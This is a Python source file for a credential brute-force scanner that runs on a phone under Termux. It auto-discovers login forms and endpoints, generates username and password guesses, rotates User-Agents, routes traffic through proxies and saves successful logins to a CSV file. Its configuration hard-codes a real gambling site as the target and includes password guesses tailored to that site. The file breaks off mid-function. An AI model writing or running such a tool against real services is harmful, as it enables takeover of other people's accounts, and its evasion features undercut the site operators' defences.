#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
bruteforce_scanner.py — Authorized web login credential tester for Termux.

Single file, Python 3.11+, stdlib-only (uses aiohttp automatically if installed,
otherwise falls back to a built-in asyncio HTTP/1.1 client). No database, no
external state, lazy generators so 50,000+ combinations fit in phone RAM.

ONLY USE AGAINST SYSTEMS YOU ARE EXPLICITLY AUTHORIZED TO TEST.

Features:
  * Auto-discovers login form fields, enctype, and candidate login endpoints
    from the HTML page and linked JavaScript bundles.
  * Auto-selects application/x-www-form-urlencoded or application/json.
  * Lazy username & password generators + streaming external wordlists.
  * Async semaphore concurrency, paced delay, retries/backoff/Retry-After.
  * Three-tier classification (SUCCESS / FAIL / UNKNOWN), CSV outputs.
  * Atomic JSON checkpointing with --resume, SIGINT-safe shutdown.
"""

from __future__ import annotations

import argparse
import asyncio
import base64
import csv
import hashlib
import ipaddress
import itertools
import json
import logging
import os
import random
import re
import signal
import socket
import ssl
import sys
import time
import zlib
from datetime import datetime, timezone
from html.parser import HTMLParser
from logging.handlers import RotatingFileHandler
from pathlib import Path
from typing import AsyncIterator, Iterator
from urllib.parse import (
    parse_qsl, quote, urlencode, urljoin, urlsplit, urlunsplit,
)

# Optional single allowed third-party dependency. Everything works without it.
try:
    import aiohttp
except ImportError:  # pragma: no cover - depends on environment
    aiohttp = None

try:
    import aiohttp_socks  # optional SOCKS connector for aiohttp
except ImportError:  # pragma: no cover
    aiohttp_socks = None


# ============================================================================
# CONFIG — EDIT HERE. Every value can also be overridden by a CLI flag.
# To retarget a different site, change BASE_URL only and run.
# ============================================================================
class CONFIG:
    # --- Target ------------------------------------------------------------
    BASE_URL = "https://www.777jaya.app/m/home"
    LOGIN_PAGE = ""          # "" => fetch BASE_URL as the login page
    ENDPOINT = ""            # "" => auto-discover from HTML + JS bundles
    MODE = "auto"            # "auto" | "form" | "json" (form = urlencoded)
    USER_FIELD = ""          # "" => auto-discover <input name=...>
    PASS_FIELD = ""          # "" => auto-discover <input name=...>
    FOLLOW_REDIRECTS = True  # follow 30x so success pages/tokens are visible
    MAX_REDIRECTS = 5
    VERIFY_TLS = True        # False disables certificate verification (lab use)
    BACKEND = "auto"         # "auto" | "aiohttp" | "stdlib"

    # --- Discovery ---------------------------------------------------------
    DISCOVER_JS = True
    DISCOVER_EXTERNAL_JS = False   # only same-origin <script src> by default
    MAX_JS_BUNDLES = 8             # cap downloads to save RAM/battery
    MAX_JS_BYTES = 1_000_000       # skip bundles bigger than ~1 MB
    DISCOVER_TIMEOUT = 12.0
    FALLBACK_USER_FIELDS = (
        "username", "user", "login", "email", "phone", "mobile",
        "account", "user_name", "uname", "name", "userid", "user_id",
    )
    FALLBACK_PASS_FIELDS = (
        "password", "pass", "passwd", "pwd", "user_password",
        "login_password", "secret", "pin",
    )
    ENDPOINT_HINTS = (
        "api", "login", "signin", "sign-in", "auth", "session", "token", "user",
    )
    ENDPOINT_EXCLUDE = (
        "logout", "signout", "sign-out", "register", "signup", "sign-up",
        "forgot", "reset", "captcha", "otp", "static", "assets", "cdn",
        ".js", ".css", ".png", ".jpg", ".jpeg", ".svg", ".woff", ".ico",
    )

    # --- Rate / concurrency / network --------------------------------------
    CONCURRENCY = 8          # phone-friendly default
    DELAY = 0.35             # minimum seconds between request starts
    TIMEOUT = 15.0           # per-request timeout in seconds
    MAX_RETRIES = 3          # retries after first failed attempt
    BACKOFF_BASE = 1.5       # exponential backoff base (seconds)
    BACKOFF_MAX = 45.0       # cap for 5xx / network backoff
    RATE_LIMIT_BACKOFF = 30.0  # base backoff for HTTP 429 (doubles each hit)
    MAX_TRIES = 0            # 0 => unlimited
    PROXY = ""               # "http://host:port" or "socks5://host:port"
    UA_ROTATE = True
    ROTATE_EVERY = 5         # rotate User-Agent every N requests (avoid churn)
    USER_AGENTS = (
        "Mozilla/5.0 (Linux; Android 14; Pixel 7) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 12; moto g(60)) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) "
        "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    )
    HEADERS = {
        "Accept": "application/json, text/html,application/xhtml+xml,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Cache-Control": "no-cache",
        "Upgrade-Insecure-Requests": "1",
    }

    # --- Built-in lazy username generator ----------------------------------
    ROLES = (
        "admin", "administrator", "root", "superadmin", "sysadmin", "manager",
        "user", "test", "guest", "demo", "player", "agent", "member", "customer",
        "support", "operator", "moderator", "owner", "account", "service",
        "api", "webmaster", "info", "sales", "help",
    )
    ROLE_SUFFIXES = ("", "123", "1", "2025", "2026")
    FIRST_NAMES = (
        "admin", "test", "user", "rahman", "ahmed", "hasan", "karim", "rahim",
        "ali", "hassan", "hussein", "mohammed", "mohammad", "islam", "hossain",
        "akbar", "jamal", "kamal", "anwar", "arif", "farhan", "imran", "noman",
        "sultan", "jason", "michael", "david", "john", "alex", "chris", "daniel",
    )
    LAST_NAMES = (
        "admin", "test", "rahman", "ahmed", "hasan", "karim", "islam", "hossain",
        "ali", "khan", "sheikh", "siddique", "islam", "smith", "jones", "brown",
        "lee", "singh", "kumar", "patel", "007", "123",
    )
    NAME_SEPARATORS = ("", ".", "_", "-")
    EMAIL_ENABLE = True
    EMAIL_DOMAINS = ("gmail.com", "yahoo.com", "hotmail.com", "outlook.com")
    PHONE_ENABLE = False       # True adds phone-shaped usernames (still lazy)
    PHONE_COUNTRY_CODES = ("880", "1", "44")
    PHONE_LOCAL_PREFIXES = ("17", "18", "19", "16", "15", "13")
    PHONE_SUFFIX_START = 10_000_000
    PHONE_SUFFIX_END = 10_000_100  # 100 numbers per prefix; widen for bigger runs

    # --- Built-in lazy password generator ----------------------------------
    COMMON_PASSWORDS = (
        "123456", "password", "123456789", "12345678", "12345", "qwerty",
        "1234567", "111111", "123123", "admin", "admin123", "letmein",
        "welcome", "monkey", "abc123", "football", "iloveyou", "1234567890",
        "000000", "password1", "qwerty123", "1q2w3e4r", "qwertyuiop",
        "passw0rd", "admin@123", "root", "toor", "test", "test123", "guest",
        "login", "changeme", "default", "secret", "master", "access",
        "shadow", "superman", "batman", "trustno1", "dragon", "sunshine",
        "princess", "baseball", "soccer", "hockey", "starwars", "whatever",
        "qazwsx", "1qaz2wsx", "zaq12wsx", "asdfgh", "zxcvbnm", "qwe123",
        "1234", "123456a", "a123456", "aa123456", "1a2b3c4d", "password123",
        "admin1234", "welcome1", "welcome123", "p@ssw0rd", "p@ssword",
        "123456789a", "123!@#", "!@#$%^&*", "654321", "987654321", "112233",
        "121212", "qwerty1", "qwerty12", "abc123456", "abcd1234", "admin2024",
        "admin2025", "admin2026", "player123", "user123", "test1234", "demo123",
        "777jaya", "jaya123", "jaya@123", "love", "lovely", "baby", "angesa",
        "kuchbhi", "india123", "bd123456", "dhaka123", "mobile123", "pass123",
        "pass@123", "secret123", "mypassword", "computer", "internet",
        "silver", "golden", "orange", "purple", "blue123", "red123",
    )
    YEARS = ("2024", "2025", "2026", "123", "1234", "01", "007")
    LEET_MAP = str.maketrans({
        "a": "@", "A": "@", "e": "3", "E": "3", "i": "1", "I": "1",
        "o": "0", "O": "0", "s": "$", "S": "$", "t": "7", "T": "7",
    })
    MAX_MUTATIONS_PER_PASSWORD = 18
    ESTIMATED_TOTAL_COMBOS = 20_000  # only used for ETA with lazy generators

    # --- Classification ----------------------------------------------------
    # Prefix a marker with "re:" to use a regular expression instead of substring.
    SUCCESS_MARKERS = (
        "welcome", "dashboard", "logout", "sign out", "my account",
        "account overview", "login successful", "signed in", "authenticated",
        "profile", "home page", "member area",
    )
    FAILURE_MARKERS = (
        "invalid", "incorrect", "wrong password", "bad credential",
        "authentication failed", "login failed", "sign in failed", "unauthorized",
        "not registered", "user not found", "account not found", "try again",
        "account locked", "captcha", "otp required", "access denied",
    )
    JSON_SUCCESS_VALUES = (
        "success", "ok", "authenticated", "logged_in", "loggedin",
        "true", "0", "200", "active",
    )
    JSON_FAILURE_VALUES = (
        "error", "fail", "failed", "invalid", "unauthorized", "denied",
        "false", "401", "403", "bad_request", "invalid_credentials",
    )
    JSON_FAILURE_CODES = (
        400, 401, 403, 404, 422, 429, -1, "400", "401", "403", "404",
        "422", "429", "-1", "ERROR", "FAIL", "FAILED", "INVALID",
        "INVALID_CREDENTIALS", "UNAUTHORIZED",
    )
    JSON_FAILURE_KEYWORDS = (
        "invalid", "incorrect", "wrong", "fail", "error", "unauthorized",
        "not found", "locked", "expired", "captcha", "otp", "denied",
    )
    TOKEN_KEYS = (
        "token", "access_token", "auth_token", "jwt", "session",
        "session_id", "sessionid", "bearer", "sid",
    )
    MARKER_CASE_SENSITIVE = False
    EVIDENCE_SNIPPET = 180

    # --- Storage / logging -------------------------------------------------
    OUTPUT_DIR = "."
    FOUND_FILE = "found_credentials.csv"
    REVIEW_FILE = "needs_review.csv"
    CHECKPOINT_FILE = "checkpoint.json"
    LOG_FILE = "scanner.log"
    CHECKPOINT_EVERY = 25          # flush checkpoint every N completed tries
    CHECKPOINT_SECONDS = 10.0      # or every N seconds, whichever comes first
    LOG_MAX_BYTES = 2_000_000      # rotating file log, phone storage friendly
    LOG_BACKUPS = 1
# ============================================================================
# END CONFIG
# ============================================================================


SUCCESS, FAIL, UNKNOWN = "SUCCESS", "FAIL", "UNKNOWN"

# ----------------------------------------------------------------------------
# Small shared helpers
# ----------------------------------------------------------------------------

def utc_now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def pair_digest(username: str, password: str) -> bytes:
    """Compact 12-byte key for RAM-cheap resume deduplication."""
    return hashlib.blake2b(
        (username + "\x00" + password).encode("utf-8", "replace"),
        digest_size=12,
    ).digest()


def one_line(text: str, limit: int = CONFIG.EVIDENCE_SNIPPET) -> str:
    text = re.sub(r"\s+", " ", text or "").strip()
    return text[:limit] + ("..." if len(text) > limit else "")


def parse_markers(markers: tuple[str, ...], case_sensitive: bool = False):
    """Compile 're:...' markers, keep plain strings as literal substrings."""
    compiled = []
    for m in markers:
        if m.startswith("re:"):
            compiled.append(("re", re.compile(m[3:], 0 if case_sensitive else re.I), m))
        else:
            compiled.append(("str", m if case_sensitive else m.lower(), m))
    return compiled


def marker_hit(markers, text: str) -> str | None:
    hay = text if CONFIG.MARKER_CASE_SENSITIVE else text.lower()
    for kind, needle, label in markers:
        if kind == "re":
            if needle.search(text):
                return label
        elif needle in hay:
            return label
    return None


def parse_retry_after(value: str) -> float | None:
    """Retry-After may be delta-seconds or an HTTP-date."""
    if not value:
        return None
    value = value.strip()
    try:
        return max(0.0, min(float(value), 600.0))
    except ValueError:
        from email.utils import parsedate_to_datetime
        try:
            dt = parsedate_to_datetime(value)
            return max(0.0, min(dt.timestamp() - time.time(), 600.0))
        except Exception:
            return None


class RequestError(Exception):
    """Network-level failure that is eligible for retry."""


class Response:
    __slots__ = ("status", "headers", "body", "url")

    def __init__(self, status: int, headers: dict, body: str, url: str):
        self.status = status
        self.headers = headers
        self.body = body
        self.url = url

    def header(self, name: str, default: str = "") -> str:
        return self.headers.get(name.lower(), default)


def _headers_to_dict(raw_headers) -> dict:
    out: dict[str, str] = {}
    for k, v in raw_headers.items():
        key = k.lower()
        if key == "set-cookie":
            # aiohttp exposes a joined string; stdlib backend joins with \n
            out[key] = (out.get(key, "") + "\n" + str(v)).strip("\n")
        else:
            out[key] = str(v)
    return out


# ----------------------------------------------------------------------------
# SECTION 1: Async HTTP backends (aiohttp preferred, stdlib fallback)
# ----------------------------------------------------------------------------

def _ssl_context(verify: bool) -> ssl.SSLContext:
    ctx = ssl.create_default_context()
    if not verify:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.set_alpn_protocols(["http/1.1"])
    except Exception:
        pass
    return ctx


class AiohttpBackend:
    """Thin wrapper around aiohttp.ClientSession (single allowed dependency)."""

    def __init__(self, cfg, proxy: str, base_url: str):
        self.cfg = cfg
        self.proxy = proxy
        self.ssl_ctx = _ssl_context(cfg.VERIFY_TLS)
        connector_kwargs = dict(
            limit=cfg.CONCURRENCY + 4,
            ttl_dns_cache=300,
            ssl=self.ssl_ctx,
        )
        connector = None
        if proxy.startswith("socks") and aiohttp_socks is not None:
            connector = aiohttp_socks.ProxyConnector.from_url(proxy, ssl=self.ssl_ctx)
        else:
            connector = aiohttp.TCPConnector(**connector_kwargs)
        common = dict(cfg.HEADERS)
        common["User-Agent"] = cfg.USER_AGENTS[0]
        parsed = urlsplit(base_url)
        common["Origin"] = f"{parsed.scheme}://{parsed.netloc}"
        common["Referer"] = base_url
        self.session = aiohttp.ClientSession(
            connector=connector, headers=common, trust_env=not proxy,
        )

    async def request(self, method: str, url: str, data: str | None,
                      headers: dict, timeout: float) -> Response:
        try:
            kwargs = dict(
                data=data,
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=timeout),
                allow_redirects=self.cfg.FOLLOW_REDIRECTS,
                max_redirects=self.cfg.MAX_REDIRECTS,
                ssl=self.ssl_ctx,
            )
            if self.proxy and not self.proxy.startswith("socks"):
                kwargs["proxy"] = self.proxy
            async with self.session.request(method, url, **kwargs) as r:
                body = await r.text(errors="replace")
                return Response(r.status, _headers_to_dict(r.headers), body, str(r.url))
        except asyncio.TimeoutError:
            raise RequestError("timeout")
        except Exception as e:
            raise RequestError(f"{type(e).__name__}: {e}") from e

    async def close(self):
        await self.session.close()


class StdlibBackend:
    """
    Dependency-free asyncio HTTP/1.1 client. Handles TLS/SNI, chunked bodies,
    gzip/deflate, cookies, redirects, HTTP CONNECT proxies and SOCKS5 proxies.
    """

    def __init__(self, cfg, proxy: str, base_url: str):
        self.cfg = cfg
        self.proxy = proxy
        self.ssl_ctx = _ssl_context(cfg.VERIFY_TLS)
        self.cookies: dict[str, str] = {}
        parsed = urlsplit(base_url)
        self.common = dict(cfg.HEADERS)
        self.common["User-Agent"] = cfg.USER_AGENTS[0]
        self.common["Origin"] = f"{parsed.scheme}://{parsed.netloc}"
        self.common["Referer"] = base_url

    def _update_cookies(self, headers: dict):
        for line in headers.get("set-cookie", "").split("\n"):
            pair = line.split(";", 1)[0].strip()
            if "=" in pair:
                k, v = pair.split("=", 1)
                self.cookies[k.strip()] = v.strip()

    async def request(self, method: str, url: str, data: str | None,
                      headers: dict, timeout: float) -> Response:
        cur_method, cur_url, cur_data = method, url, data
        for _ in range(self.cfg.MAX_REDIRECTS + 1):
            resp = await asyncio.wait_for(
                self._one_request(cur_method, cur_url, cur_data, headers, timeout),
                timeout=timeout + 2,
            )
            self._update_cookies(resp.headers)
            loc = resp.header("location")
            if not (self.cfg.FOLLOW_REDIRECTS and loc and resp.status in (301, 302, 303, 307, 308)):
                return resp
            cur_url = urljoin(cur_url, loc)
            if resp.status in (301, 302, 303) and cur_method == "POST":
                cur_method, cur_data = "GET", None
        return resp

    async def _connect(self, host: str, port: int, tls: bool, timeout: float):
        """Open a TCP socket directly, via HTTP CONNECT, or via SOCKS5."""
        if not self.proxy:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(
                    host, port, ssl=self.ssl_ctx if tls else None,
                    server_hostname=host if tls else None,
                ),
                timeout=timeout,
            )
            return reader, writer, False

        p = urlsplit(self.proxy)
        phost = p.hostname or ""
        pport = p.port or (1080 if p.scheme.startswith("socks") else 8080)
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(phost, pport), timeout=timeout,
        )
        pauth = ""
        if p.username:
            cred = f"{p.username}:{p.password or ''}".encode()
            pauth = "Proxy-Authorization: Basic " + base64.b64encode(cred).decode() + "\r\n"

        if p.scheme.startswith("socks"):
            # RFC 1928 SOCKS5 CONNECT (no auth or username/password auth)
            if p.username:
                writer.write(b"\x05\x01\x02")
            else:
                writer.write(b"\x05\x01\x00")
            await writer.drain()
            ver, method = await asyncio.wait_for(reader.readexactly(2), timeout)
            if ver != 5 or method == 0xFF:
                raise RequestError("SOCKS5 negotiation failed")
            if method == 0x02:
                cred = f"{p.username}:{p.password or ''}".encode()
                writer.write(b"\x01" + bytes([len(p.username or "")]) +
                             (p.username or "").encode() + bytes([len(cred)]) + cred)
                await writer.drain()
                await asyncio.wait_for(reader.readexactly(2), timeout)
            try:
                ip = ipaddress.ip_address(host)
                atyp, addr = (1, ip.packed) if ip.version == 4 else (4, ip.packed)
            except ValueError:
                bhost = host.encode("idna")
                atyp, addr = 3, bytes([len(bhost)]) + bhost
            writer.write(b"\x05\x01\x00" + bytes([atyp]) + addr +
                         struct_pack_port(port))
            await writer.drain()
            head = await asyncio.wait_for(reader.readexactly(4), timeout)
            if head[0] != 5 or head[1] != 0:
                raise RequestError(f"SOCKS5 connect failed (code {head[1]})")
            atyp = head[3]
            if atyp == 1:
                await reader.readexactly(4)
            elif atyp == 4:
                await reader.readexactly(16)
            elif atyp == 3:
                n = (await reader.readexactly(1))[0]
                await reader.readexactly(n)
            await reader.readexactly(2)
            if tls:
                await writer.start_tls(self.ssl_ctx, server_hostname=host)
            return reader, writer, False

        if tls:
            writer.write(
                f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n{pauth}\r\n".encode()
            )
            await writer.drain()
            head = await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), timeout)
            status_line = head.split(b"\r\n", 1)[0].decode("latin-1")
            if " 200 " not in status_line:
                raise RequestError(f"HTTP proxy CONNECT failed: {status_line}")
            await writer.start_tls(self.ssl_ctx, server_hostname=host)
            return reader, writer, False
        return reader, writer, True  # absolute-form request target

    async def _one_request(self, method: str, url: str, data: str | None,
                           headers: dict, timeout: float) -> Response:
        u = urlsplit(url)
        tls = u.scheme == "https"
        host = u.hostname or ""
        port = u.port or (443 if tls else 80)
        reader, writer, proxy_absolute = await self._connect(host, port, tls, timeout)
        try:
            target = url if proxy_absolute else (u.path or "/") + (("?" + u.query) if u.query else "")
            hdrs = dict(self.common)
            hdrs.update(headers)
            hdrs["Host"] = u.netloc
            hdrs["Connection"] = "close"
            if self.cookies:
                hdrs["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
            body_bytes = data.encode("utf-8") if data is not None else b""
            if body_bytes:
                hdrs["Content-Length"] = str(len(body_bytes))
            lines = [f"{method} {target} HTTP/1.1"]
            lines += [f"{k}: {v}" for k, v in hdrs.items()]
            raw_req = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1", "replace") + body_bytes
            writer.write(raw_req)
            await writer.drain()
            head = await reader.readuntil(b"\r\n\r\n")
            parts = head.decode("latin-1", "replace").split("\r\n")
            status_line = parts[0]
            m = re.match(r"HTTP/\d\.\d\s+(\d{3})", status_line)
            status = int(m.group(1)) if m else 0
            resp_headers: dict[str, str] = {}
            for line in parts[1:]:
                if ":" in line:
                    k, v = line.split(":", 1)
                    key = k.lower().strip()
                    resp_headers[key] = (
                        (resp_headers[key] + "\n" + v.strip()) if key == "set-cookie" and key in resp_headers
                        else v.strip()
                    )
            raw_body = await self._read_body(reader, resp_headers)
            enc = "utf-8"
            ct = resp_headers.get("content-type", "")
            cm = re.search(r"charset=([A-Za-z0-9_-]+)", ct, re.I)
            if cm:
                enc = cm.group(1)
            return Response(status, resp_headers, raw_body.decode(enc, "replace"), url)
        finally:
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass

    @staticmethod
    async def _read_body(reader: asyncio.StreamReader, headers: dict) -> bytes:
        te = headers.get("transfer-encoding", "").lower()
        if "chunked" in te:
            chunks = []
            while True:
                line = await reader.readline()
                if not line:
                    break
                try:
                    size = int(line.split(b";", 1)[0].strip(), 16)
                except ValueError:
                    break
                if size == 0:
                    while True:  # drain trailers
                        t = await reader.readline()
                        if not t or t in (b"\r\n", b"\n"):
                            break
                    break
                chunks.append(await reader.readexactly(size))
                await reader.readexactly(2)
            raw = b"".join(chunks)
        elif "content-length" in headers:
            try:
                length = max(0, int(headers["content-length"]))
            except ValueError:
                length = 0
            raw = await reader.readexactly(length) if length else b""
        else:
            raw = await reader.read()
        ce = headers.get("content-encoding", "").lower()
        if "gzip" in ce or "x-gzip" in ce:
            try:
                raw = zlib.decompress(raw, 16 + zlib.MAX_WBITS)
            except zlib.error:
                pass
        elif "deflate" in ce:
            try:
                raw = zlib.decompress(raw)
            except zlib.error:
                try:
                    raw = zlib.decompress(raw, -zlib.MAX_WBITS)
                except zlib.error:
                    pass
        return raw

    async def close(self):
        """Stdlib backend holds no persistent sockets; nothing to release."""
        return


def struct_pack_port(port: int) -> bytes:
    return bytes(((port >> 8) & 0xFF, port & 0xFF))


def make_backend(cfg, proxy: str, base_url: str):
    """Choose the HTTP engine, preferring aiohttp unless SOCKS needs stdlib."""
    choice = cfg.BACKEND.lower()
    if choice == "stdlib":
        return StdlibBackend(cfg, proxy, base_url), "stdlib"
    if choice == "aiohttp":
        if aiohttp is None:
            raise RuntimeError("--backend aiohttp requested but aiohttp is not installed")
        if proxy.startswith("socks") and aiohttp_socks is None:
            raise RuntimeError("SOCKS proxy with aiohttp requires aiohttp_socks; use --backend stdlib")
        return AiohttpBackend(cfg, proxy, base_url), "aiohttp"
    if aiohttp is not None and not (proxy.startswith("socks") and aiohttp_socks is None):
        return AiohttpBackend(cfg, proxy, base_url), "aiohttp"
    return StdlibBackend(cfg, proxy, base_url), "stdlib"


# ----------------------------------------------------------------------------
# SECTION 2: Login page parsing & endpoint / field / mode auto-discovery
# ----------------------------------------------------------------------------

class LoginPageParser(HTMLParser):
    """Collect forms, input fields, script/link URLs and <base href>."""

    def __init__(self, page_url: str):
        super().__init__(convert_charrefs=True)
        self.page_url = page_url
        self.base_href = page_url
        self.forms: list[dict] = []
        self.inputs: list[dict] = []
        self.scripts: list[str] = []
        self._form_stack: list[dict] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]):
        a = {k.lower(): (v or "") for k, v in attrs}
        if tag == "base" and a.get("href"):
            self.base_href = urljoin(self.page_url, a["href"])
        elif tag == "form":
            form = {
                "action": a.get("action", ""),
                "method": a.get("method", "get").upper(),
                "enctype": a.get("enctype", ""),
                "inputs": [],
            }
            self.forms.append(form)
            self._form_stack.append(form)
        elif tag == "input" and a.get("name"):
            item = {"name": a["name"].strip(), "type": a.get("type", "text").lower()}
            self.inputs.append(item)
            if self._form_stack:
                self._form_stack[-1]["inputs"].append(item)
        elif tag == "script" and a.get("src"):
            self.scripts.append(urljoin(self.base_href, a["src"]))
        elif tag == "link" and a.get("href"):
            self.scripts.append(urljoin(self.base_href, a["href"]))

    def handle_endtag(self, tag: str):
        if tag == "form" and self._form_stack:
            self._form_stack.pop()


# Regexes for endpoint extraction from HTML + JS bundles
_ASSIGN_URL_RE = re.compile(
    r"""(?:fetch|axios\.(?:post|get|request|put)|url\s*[:=]|endpoint\s*[:=]|"""
    r"""action\s*[:=]|path\s*[:=]|apiUrl\s*[:=]|baseURL\s*[:=])\s*\(?\s*"""
    r"""['"`]([^'"`\s]{2,200})['"`]""", re.I,
)
_QUOTED_PATH_RE = re.compile(
    r"""['"`](/[A-Za-z0-9_./?=&%:-]{2,160})['"`]"""
)
_JSON_HINT_RE = re.compile(r"application/json|JSON\.stringify|responseType\s*:\s*['\"]json", re.I)


def resolve_endpoint(candidate: str, base_url: str) -> str:
    candidate = candidate.strip()
    if not candidate:
        return base_url
    if candidate.startswith(("http://", "https://")):
        return candidate.split("#", 1)[0]
    parsed = urlsplit(base_url)
    origin = f"{parsed.scheme}://{parsed.netloc}"
    base = origin + "/" if candidate.startswith("/") else base_url
    return urljoin(base, candidate).split("#", 1)[0]


def _endpoint_score(path: str, cfg, from_form: bool = False) -> float:
    low = path.lower()
    if any(bad in low for bad in cfg.ENDPOINT_EXCLUDE):
        return -100.0
    score = 10.0 if from_form else 0.0
    for hint in cfg.ENDPOINT_HINTS:
        if hint in low:
            score += 4.0 if hint in ("login", "signin", "sign-in", "auth") else 2.0
    if "/api/" in low or low.startswith("/api"):
        score += 3.0
    if low.count("/") > 5:
        score -= 2.0
    return score


async def _protected_fetch(backend, url: str, timeout: float) -> str | None:
    try:
        r = await backend.request("GET", url, None, {}, timeout)
        return r.body if 200 <= r.status < 400 else None
    except (RequestError, asyncio.TimeoutError, OSError):
        return None


async def discover(cfg, say) -> dict:
    """Fetch login page + linked JS, discover fields, endpoint and submit mode."""
    page_url = cfg.LOGIN_PAGE or cfg.BASE_URL
    say(f"Fetching login page: {page_url}")
    backend, backend_name = make_backend(cfg, cfg.PROXY, cfg.BASE_URL)
    html_text = ""
    try:
        r = await _protected_fetch(backend, page_url, cfg.DISCOVER_TIMEOUT)
        if r is None:
            say("WARNING: could not fetch login page; using configured fallbacks.")
        else:
            html_text = r
            say(f"Login page fetched ({len(html_text):,} bytes) via {backend_name}.")
    finally:
        await backend.close()

    parser = LoginPageParser(page_url)
    if html_text:
        try:
            parser.feed(html_text)
        except Exception as e:
            say(f"WARNING: HTML parse error: {e}")

    all_names = [i["name"] for i in parser.inputs]
    say(f"Inputs discovered: {', '.join(all_names) if all_names else '(none)'}")

    # Pick the form that most looks like a login form.
    best_form = None
    best_score = 0
    for form in parser.forms:
        names = [i["name"].lower() for i in form["inputs"]]
        types = [i["type"] for i in form["inputs"]]
        s = 0
        if "password" in types:
            s += 6
        if any(any(f in n for f in cfg.FALLBACK_PASS_FIELDS) for n in names):
            s += 4
        if any(any(f in n for f in cfg.FALLBACK_USER_FIELDS) for n in names):
            s += 4
        if form["method"] == "POST":
            s += 1
        if s > best_score:
            best_form, best_score = form, s
    form_inputs = best_form["inputs"] if best_form else parser.inputs
    if best_form:
        say(f"Login form: method={best_form['method']} enctype={best_form['enctype'] or '(default)'} "
            f"action={best_form['action'] or '(self)'}")

    def choose_field(kind: str) -> str:
        fallbacks = cfg.FALLBACK_PASS_FIELDS if kind == "pass" else cfg.FALLBACK_USER_FIELDS
        password_type = kind == "pass"
        # exact match first, then substring match, then input[type=password]
        for exact in fallbacks:
            for i in form_inputs:
                if i["name"].lower() == exact and (i["type"] == "password") == password_type:
                    return i["name"]
        for i in form_inputs:
            n = i["name"].lower()
            if any(f in n for f in fallbacks):
                return i["name"]
        if password_type:
            for i in form_inputs:
                if i["type"] == "password":
                    return i["name"]
            return fallbacks[0]
        for i in form_inputs:
            if i["type"] in ("text", "email", "tel", "search"):
                return i["name"]
        return fallbacks[0]

    user_field = cfg.USER_FIELD or choose_field("user")
    pass_field = cfg.PASS_FIELD or choose_field("pass")
    say(f"Fields -> username: '{user_field}' | password: '{pass_field}'")

    # --- Collect candidate endpoints from form action, HTML and JS bundles ---
    sources: list[tuple[str, str]] = []
    if best_form and best_form["action"]:
        sources.append((resolve_endpoint(best_form["action"], parser.base_href), "form action"))

    corpus = html_text
    js_hint = False
    if cfg.DISCOVER_JS and parser.scripts:
        js_backend, _ = make_backend(cfg, cfg.PROXY, cfg.BASE_URL)
        try:
            origin = urlsplit(cfg.BASE_URL).netloc
            fetched = 0
            for src in dict.fromkeys(parser.scripts):
                if fetched >= cfg.MAX_JS_BUNDLES:
                    break
                if not src.lower().split("?")[0].endswith(".js"):
                    continue
                if not cfg.DISCOVER_EXTERNAL_JS and urlsplit(src).netloc != origin:
                    continue
                try:
                    r = await js_backend.request("GET", src, None, {}, cfg.DISCOVER_TIMEOUT)
                except (RequestError, asyncio.TimeoutError, OSError) as e:
                    say(f"  JS fetch failed {src}: {one_line(str(e), 90)}")
                    continue
                if r.status == 200 and len(r.body) <= cfg.MAX_JS_BYTES:
                    fetched += 1
                    say(f"  Scanning JS bundle: {src} ({len(r.body):,} bytes)")
                    if _JSON_HINT_RE.search(r.body):
                        js_hint = True
                    corpus += "\n" + r.body
        finally:
            await js_backend.close()

    for regex, tag in ((_ASSIGN_URL_RE, "url assignment"), (_QUOTED_PATH_RE, "quoted path")):
        for m in regex.finditer(corpus or ""):
            raw = m.group(1).split("#", 1)[0]
            if raw.startswith(("data:", "mailto:", "tel:", "http://", "https://")):
                continue
            if any(raw.lower().split("?")[0].endswith(ext) for ext in (".js", ".css", ".png", ".svg", ".jpg", ".woff")):
                continue
            sources.append((resolve_endpoint(raw, parser.base_href), tag))

    scored: dict[str, tuple[float, str]] = {}
    for url, tag in sources:
        sc = _endpoint_score(url, cfg, from_form=(tag == "form action"))
        if sc > 0 and (url not in scored or sc > scored[url][0]):
            scored[url] = (sc, tag)

    ranked = sorted(scored.items(), key=lambda kv: -kv[1][0])
    if ranked:
        say("Endpoint candidates (score, source, URL):")
        for url, (sc, tag) in ranked[:12]:
            say(f"  {sc:5.1f}  {tag:<15} {url}")
    else:
        say("No endpoint candidates found in HTML/JS.")

    if cfg.ENDPOINT:
        endpoint = resolve_endpoint(cfg.ENDPOINT, cfg.BASE_URL)
        say(f"Endpoint selected (configured): {endpoint}")
    elif ranked:
        endpoint = ranked[0][0]
        say(f"Endpoint selected (auto): {endpoint}")
    else:
        endpoint = cfg.BASE_URL
        say(f"Endpoint selected (fallback = base URL): {endpoint}")

    # --- Mode auto-selection ------------------------------------------------
    enctype = (best_form["enctype"] if best_form else "").lower()
    if cfg.MODE.lower() in ("form", "json"):
        mode = cfg.MODE.lower()
        reason = "configured"
    elif "json" in enctype:
        mode, reason = "json", "form enctype=application/json"
    elif js_hint and ("/api/" in endpoint.lower() or ranked):
        mode, reason = "json", "JS bundle uses JSON / application/json"
    elif "/api/" in endpoint.lower():
